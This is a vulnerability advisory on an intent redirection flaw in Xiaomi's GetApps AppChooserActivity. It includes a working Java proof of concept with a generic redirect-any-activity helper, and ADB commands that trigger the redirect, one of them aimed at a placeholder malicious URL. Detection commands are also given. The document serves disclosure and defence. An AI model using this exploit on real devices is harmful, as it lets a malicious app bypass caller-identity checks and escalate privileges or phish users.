# MD05: GetApps -- AppChooserActivity Intent Redirection `[MEDIUM]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | MEDIUM                                                       |
| CWE        | CWE-940 (Improper Verification of Source of a Communication Channel) |
| Package    | com.xiaomi.mipicks                                           |
| Component  | com.xiaomi.market.appchooser.AppChooserActivity              |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

`AppChooserActivity` in Xiaomi's GetApps (`com.xiaomi.mipicks`) is an exported activity
that accepts a `targetIntent` extra and passes it directly to `startActivity()`. The
activity performs no validation on the supplied intent -- no whitelist check against
the target component, package, or action.

A malicious app can supply a crafted `targetIntent` pointing to any exported activity
within any package, effectively using the GetApps app as an intent proxy. This bypasses
intent-based permission checks and can be used to:

- Launch protected activities that normally check the caller's UID/package.
- Chain with other exported components that trust the GetApps signature.
- Redirect user interaction flows for phishing.

## Impact

Intent redirection through a trusted system-signed app (Xiaomi signature) allows a
malicious application to escalate privileges by proxying intents through GetApps.
Activities that perform sender-based access control (checking calling UID or package
name) will see the GetApps UID rather than the attacker's UID, bypassing those checks.

This class of vulnerability (intent redirection / proxy) is commonly chainable to
higher severity when combined with internal/unexported activities that rely on
caller-identity for authorization.

## PoC (Java)

```java
public class GetAppsIntentRedirectPoc {
    // AndroidManifest.xml requires no special permissions

    public static void triggerRedirect(Context context) {
        // Craft the target intent -- this will be launched by GetApps,
        // not by our app. The target activity sees GetApps's UID.
        Intent targetIntent = new Intent();
        targetIntent.setComponent(new ComponentName(
            "com.android.settings",
            "com.android.settings.Settings$DevelopmentSettingsActivity"
        ));

        // Wrap it in the AppChooserActivity intent
        Intent proxyIntent = new Intent();
        proxyIntent.setComponent(new ComponentName(
            "com.xiaomi.mipicks",
            "com.xiaomi.market.appchooser.AppChooserActivity"
        ));
        proxyIntent.putExtra("targetIntent", targetIntent);
        proxyIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

        context.startActivity(proxyIntent);
    }

    // Generic redirect: launch any activity through GetApps
    public static void redirectToActivity(Context context,
                                          String targetPackage,
                                          String targetClass) {
        Intent targetIntent = new Intent();
        targetIntent.setComponent(new ComponentName(targetPackage, targetClass));

        Intent proxyIntent = new Intent();
        proxyIntent.setComponent(new ComponentName(
            "com.xiaomi.mipicks",
            "com.xiaomi.market.appchooser.AppChooserActivity"
        ));
        proxyIntent.putExtra("targetIntent", targetIntent);
        proxyIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

        context.startActivity(proxyIntent);
    }
}
```

## PoC (ADB)

```bash
# Launch a protected Settings activity through GetApps redirect
adb shell am start -n com.xiaomi.mipicks/com.xiaomi.market.appchooser.AppChooserActivity \
    --es targetIntent "component=com.android.settings/.Settings\$DevelopmentSettingsActivity"

# Or use a URI-encoded intent string for more complex targets
adb shell am start -n com.xiaomi.mipicks/com.xiaomi.market.appchooser.AppChooserActivity \
    --es targetIntent "action=android.intent.action.VIEW#data=http://evil.example.com#"

# Verify the redirect occurred (check logcat for activity stack)
adb shell dumpsys activity activities | grep -A5 "AppChooserActivity"
adb logcat | grep -E "AppChooser|startActivity"
```

## Detection

```bash
# Verify AppChooserActivity is exported
adb shell dumpsys package com.xiaomi.mipicks | grep -A30 "AppChooserActivity"

# Check the intent filter for submitted intent extras
adb shell dumpsys package com.xiaomi.mipicks | grep -A10 "targetIntent"

# Monitor for intent redirection chains at runtime
adb logcat | grep "AppChooserActivity"

# Scan for other exported activities that accept Intent extras for redirection
adb shell dumpsys package | grep -B5 "targetIntent\|proxyIntent\|forwardIntent\|extra_intent"
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| com.xiaomi.mipicks (MIUI 13) | Yes |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-940: https://cwe.mitre.org/data/definitions/940.html
